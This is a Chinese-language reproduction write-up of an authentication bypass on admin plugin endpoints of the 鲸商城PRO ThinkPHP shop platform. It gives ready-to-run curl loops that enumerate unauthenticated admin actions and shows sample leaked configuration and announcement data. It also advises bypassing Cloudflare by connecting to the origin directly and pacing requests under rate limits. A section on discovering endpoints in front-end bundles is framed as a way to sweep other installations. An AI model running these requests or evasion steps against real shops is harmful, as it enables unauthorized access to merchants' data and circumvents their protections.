# 鲸商城PRO 插件后台只读接口免登录（复现步骤）

## 0. 前置
- 目标：鲸商城 PRO（ThinkPHP 8 商城），插件路由形态 `POST /index.php/plugin/<Plugin>/{Admin|Api|AdminServer}/<action>`
- 无需账号 / Cookie / Token
- 目标在 Cloudflare 后：`curl --noproxy '*'` 直连源站；请求间隔 ≥1.25s（实测 1.3s 稳定，稳妥 3.5–5s）
- **路由前缀注意**：2026-11-09 实测该站裸 `/plugin/...` 一律 404（~2308B ThinkPHP File Not Found），必须带 `/index.php/plugin/...`。若裸路径 404 先换前缀重试，再判未安装。
- 只做只读验证；写动作仅做一次无副作用负控

## 1. 安装性判据
```bash
# 不存在的插件/控制器 → ThinkPHP 404 页（实测 2308B "File Not Found"）
curl -s --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  https://TARGET/index.php/plugin/HideStock/Admin/fetchConfig
```
- 404 + ~2308B = 插件未安装 / 路由不存在 / 前缀不对
- 200 + JSON = 控制器存在，继续下一步

## 2. 只读动作枚举（实测命中的 5 个）
```bash
H='X-Requested-With: XMLHttpRequest'
for u in \
  /index.php/plugin/ZNavigation/Admin/fetchConfig \
  /index.php/plugin/MerchantNotice/Admin/fetchData \
  /index.php/plugin/CustomKefu/Api/fetchFields \
  /index.php/plugin/CustomKefu/Api/trace \
  /index.php/plugin/ExchangeRate/AdminServer/getConfig ; do
  echo "== $u"
  curl -s --noproxy '*' -X POST -H "$H" -H 'Content-Length: 0' "https://TARGET$u" \
    -w '\n[%{http_code} %{size_download}B]\n'
  sleep 4
done
```

### 实测回显（脱敏后的字段形态）
```
POST /index.php/plugin/ZNavigation/Admin/fetchConfig
  HTTP 200, 66B
  {"code":200,"data":{"status":0,"title":"快捷导航","icons":[]}}

POST /index.php/plugin/MerchantNotice/Admin/fetchData
  HTTP 200, 915B
  {"code":200,"data":{"status":1,"title":"【重要通知】…（运营公告标题）",
                      "content":"<p>…（富文本正文）</p>",
                      "frequency":"daily","close_delay":2,"version":42,
                      "dismiss_enabled":0}}

POST /index.php/plugin/CustomKefu/Api/fetchFields
  HTTP 200, 1224B
  {"code":200,"data":{"status":1,"fields":[
     {"key":"<key1>","name":"Telegram","icon":"…","placeholder":"…","action":"copy"},
     {"key":"<key2>","name":"土豆"}, {"key":"<key3>","name":"海鸥"},
     {"key":"<key4>","name":"蝙蝠"}, {"key":"<key5>","name":"SafeW"}],
     "debug":0}}

POST /index.php/plugin/CustomKefu/Api/trace                → 200（同一插件只读动作）
POST /index.php/plugin/ExchangeRate/AdminServer/getConfig  → 200, 130B
  {"code":200,"msg":"success","data":{"status":1,"rate":"7.09","currency_name":"<masked>","fee_amount":"1.5"}}
```

## 3. 判据
- 命中：HTTP 200 且 body 为 `{"code":200,"data":{…}}`，data 内是插件业务字段（配置项 / 公告富文本 / 字段定义 / 汇率）。
- 未命中：`{"code":401,"msg":"请先登录！"}` → 该动作有鉴权，换下一个候选动作，别下"越权"结论。
- 控制器名不一定等于插件名：ExchangeRate 的可用控制器是 `AdminServer`（`Admin/index` 为 404）。

## 4. 写动作负控（必做，决定定级）
```bash
# 用当前已有值回写，不改变业务数据
curl -s --noproxy '*' -X POST \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'status=0&title=快捷导航&icons=' \
  https://TARGET/index.php/plugin/ZNavigation/Admin/saveConfig
# 实测：HTTP/2 200, 66B
# {"code":401,"msg":"请先登录！","time":<ts>,"data":null}
```
- 写动作 401 ⇒ 免登录仅来自**动作级白名单**，插件写面未打开 ⇒ 定级只能到 low（信息泄露）。
- 写动作 200 且回显变化 ⇒ 升级为未授权配置篡改，需立即回滚并重新定级。

## 5. 端点发现（打新同款目标的通用做法）
```bash
# 从商城前端 bundle 提插件路由
curl -s --noproxy '*' https://TARGET/ | grep -oE '/static/[^"]+\.js' | sort -u
# 逐个下载后：
grep -oE 'plugin/[A-Za-z0-9_]+/(Admin|Api|AdminServer)/[A-Za-z0-9_]+' bundle.js | sort -u
```
插件名也可从商城插件市场常用清单套用：ZNavigation、MerchantNotice、CustomKefu、ExchangeRate、HideStock、Coupon、Seckill 等。

## 6. 常见失败原因
| 现象 | 原因 / 处理 |
|---|---|
| 403 + HTML challenge | 走了代理出口；加 `--noproxy '*'` 直连源站 |
| 404 + ~2308B ThinkPHP 页 | 插件未安装 / 漏了 `/index.php/` 前缀 / 控制器动作大小写不符（ThinkPHP 控制器名首字母大写） |
| 500 / 参数错误 | 补 `Content-Length: 0`，或带空 form body |
| 429 / CF 限速 | 退避 60s，请求间隔拉到 ≥5s，不要并发 |

## 7. 影响面
- 泄露：后台插件配置（导航、汇率）、面向全站商家的运营公告（标题+富文本+推送频率）、客服渠道字段 key/展示名/图标。
- 不构成：配置写入、文件上传、代码执行（写动作均被鉴权层拦截）；两轮验证均未取到 DB DSN、支付密钥、短信 AK/SK、admin token 等凭据材料。
- 可复用价值：这类"只在 Admin/Api 控制器上挂了登录中间件、动作级白名单漏配"的形态，是鲸商城 PRO 插件体系的通用弱点，换插件名即可横扫。